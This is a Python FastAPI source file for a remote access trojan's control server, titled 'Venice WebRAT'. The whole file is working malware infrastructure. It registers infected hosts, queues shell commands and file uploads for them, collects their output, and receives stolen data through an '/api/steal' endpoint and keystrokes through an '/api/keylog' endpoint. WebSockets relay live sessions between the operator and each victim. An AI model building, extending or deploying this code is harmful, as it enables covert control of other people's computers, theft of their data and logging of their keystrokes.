import os, hmac, json, base64
from datetime import datetime
from typing import Dict, Set

from dotenv import load_dotenv
load_dotenv()

from fastapi import (FastAPI, Request, Form, WebSocket, WebSocketDisconnect,
                     Header, HTTPException, Depends, UploadFile, File)
from fastapi.responses import HTMLResponse, RedirectResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from starlette.middleware.sessions import SessionMiddleware
from sqlalchemy.orm import Session as OrmSession

from .db import Base, engine, SessionLocal, AgentSession, Task, StealDump, Keylog

Base.metadata.create_all(bind=engine)

OP_USER = os.getenv("OP_USER", "admin")
OP_PASS = os.getenv("OP_PASS", "admin")
AGENT_TOKEN = os.getenv("AGENT_TOKEN", "change-me")
SECRET_KEY = os.getenv("SECRET_KEY", "change-me-please")

app = FastAPI(title="Venice WebRAT")
app.add_middleware(SessionMiddleware, secret_key=SECRET_KEY)
app.mount("/static", StaticFiles(directory="app/static"), name="static")
templates = Jinja2Templates(directory="app/templates")

AGENTS: Dict[str, WebSocket] = {}
OPS: Dict[str, Set[WebSocket]] = {}


def get_db():
    d = SessionLocal()
    try:
        yield d
    finally:
        d.close()


def require_agent(token):
    if not token or not hmac.compare_digest(token, AGENT_TOKEN):
        raise HTTPException(401, "bad agent token")


def require_op(request):
    if not request.session.get("op"):
        raise HTTPException(401, "login required")


@app.get("/", response_class=HTMLResponse)
def home(request: Request):
    return RedirectResponse("/panel" if request.session.get("op") else "/login")


@app.get("/login", response_class=HTMLResponse)
def login_page(request: Request, error: str = ""):
    return templates.TemplateResponse("login.html", {"request": request, "error": error})


@app.post("/login")
def login(request: Request, username: str = Form(""), password: str = Form("")):
    ok = (hmac.compare_digest(username, OP_USER) and hmac.compare_digest(password, OP_PASS))
    if not ok:
        return RedirectResponse("/login?error=1", status_code=303)
    request.session["op"] = True
    return RedirectResponse("/panel", status_code=303)


@app.get("/logout")
def logout(request: Request):
    request.session.clear()
    return RedirectResponse("/login")


@app.get("/panel", response_class=HTMLResponse)
def panel(request: Request, db: OrmSession = Depends(get_db)):
    if not request.session.get("op"):
        return RedirectResponse("/login")
    rows = db.query(AgentSession).order_by(AgentSession.last_seen.desc()).all()
    return templates.TemplateResponse("dashboard.html", {"request": request, "sessions": rows})


@app.get("/panel/{sid}", response_class=HTMLResponse)
def session_page(sid: str, request: Request, db: OrmSession = Depends(get_db)):
    if not request.session.get("op"):
        return RedirectResponse("/login")
    s = db.get(AgentSession, sid)
    if not s:
        return RedirectResponse("/panel")
    return templates.TemplateResponse("session.html", {"request": request, "s": s})


@app.get("/healthz")
def healthz():
    return {"ok": True}


# ------------------------------------------------------------------ agente ---
@app.post("/api/register")
def register(request: Request, payload: dict, x_agent_token: str = Header(None),
             db: OrmSession = Depends(get_db)):
    require_agent(x_agent_token)
    ip = request.client.host if request.client else ""
    s = AgentSession(hostname=str(payload.get("hostname", ""))[:120],
                     username=str(payload.get("username", ""))[:120],
                     os_name=str(payload.get("os_name", ""))[:120],
                     meta=str(payload.get("meta", "{}"))[:4000], ip=ip)
    db.add(s)
    db.commit()
    db.refresh(s)
    return {"sid": s.id}


@app.post("/api/heartbeat")
def heartbeat(payload: dict, x_agent_token: str = Header(None), db: OrmSession = Depends(get_db)):
    require_agent(x_agent_token)
    s = db.get(AgentSession, payload.get("sid"))
    if s:
        s.last_seen = datetime.utcnow()
        db.commit()
    return {"ok": True}


@app.get("/api/tasks")
def pull_tasks(sid: str, x_agent_token: str = Header(None), db: OrmSession = Depends(get_db)):
    require_agent(x_agent_token)
    rows = (db.query(Task).filter(Task.session_id == sid, Task.status == "pending")
              .order_by(Task.id).limit(10).all())
    for t in rows:
        t.status = "sent"
    db.commit()
    return [{"id": t.id, "type": t.type, "cmd": t.cmd} for t in rows]


@app.post("/api/result")
def post_result(payload: dict, x_agent_token: str = Header(None), db: OrmSession = Depends(get_db)):
    require_agent(x_agent_token)
    t = db.get(Task, payload.get("id"))
    if t:
        t.output = str(payload.get("output", ""))[:500000]
        t.exit_code = payload.get("code")
        t.status = "done"
        db.commit()
    return {"ok": True}


@app.post("/api/steal")
def post_steal(payload: dict, x_agent_token: str = Header(None), db: OrmSession = Depends(get_db)):
    require_agent(x_agent_token)
    db.add(StealDump(session_id=payload.get("sid"), kind=payload.get("kind", "system"),
                     data=json.dumps(payload.get("data", {}))))
    db.commit()
    return {"ok": True}


@app.post("/api/keylog")
def post_keylog(payload: dict, x_agent_token: str = Header(None), db: OrmSession = Depends(get_db)):
    require_agent(x_agent_token)
    db.add(Keylog(session_id=payload.get("sid"), text=str(payload.get("text", ""))[:20000]))
    db.commit()
    return {"ok": True}


# ------------------------------------------------------------------- panel ---
@app.get("/api/session/{sid}/tasks")
def api_tasks(sid: str, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    rows = (db.query(Task).filter(Task.session_id == sid).order_by(Task.id.desc()).limit(80).all())
    return [{"id": t.id, "type": t.type, "cmd": t.cmd, "status": t.status,
             "output": t.output, "code": t.exit_code} for t in rows]


@app.post("/api/session/{sid}/task")
def api_queue(sid: str, payload: dict, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    t = Task(session_id=sid, type=payload.get("type", "shell"), cmd=str(payload.get("cmd", "")))
    db.add(t)
    db.commit()
    return {"id": t.id}


@app.post("/api/session/{sid}/upload")
async def api_upload(sid: str, request: Request, file: UploadFile = File(...),
                     db: OrmSession = Depends(get_db)):
    require_op(request)
    data = await file.read()
    if len(data) > 6_000_000:
        raise HTTPException(413, "muy grande")
    t = Task(session_id=sid, type="file_put",
             cmd=json.dumps({"name": file.filename, "b64": base64.b64encode(data).decode()}))
    db.add(t)
    db.commit()
    return {"id": t.id}


@app.get("/api/session/{sid}/steal")
def api_steal(sid: str, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    rows = (db.query(StealDump).filter(StealDump.session_id == sid).order_by(StealDump.id.desc()).all())
    return [{"kind": d.kind, "data": json.loads(d.data or "{}"), "created": d.created.isoformat()} for d in rows]


@app.get("/api/session/{sid}/keylog")
def api_keylog(sid: str, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    rows = (db.query(Keylog).filter(Keylog.session_id == sid).order_by(Keylog.id.desc()).limit(200).all())
    return {"text": "".join(r.text for r in reversed(rows))}


@app.websocket("/ws/agent/{sid}")
async def ws_agent(ws: WebSocket, sid: str):
    await ws.accept()
    AGENTS[sid] = ws
    try:
        while True:
            msg = await ws.receive_text()
            for op in list(OPS.get(sid, ())):
                try:
                    await op.send_text(msg)
                except Exception:
                    pass
    except WebSocketDisconnect:
        pass
    finally:
        AGENTS.pop(sid, None)


@app.websocket("/ws/op/{sid}")
async def ws_op(ws: WebSocket, sid: str):
    await ws.accept()
    OPS.setdefault(sid, set()).add(ws)
    try:
        while True:
            msg = await ws.receive_text()
            agent = AGENTS.get(sid)
            if agent:
                try:
                    await agent.send_text(msg)
                except Exception:
                    pass
    except WebSocketDisconnect:
        pass
    finally:
        OPS.get(sid, set()).discard(ws)
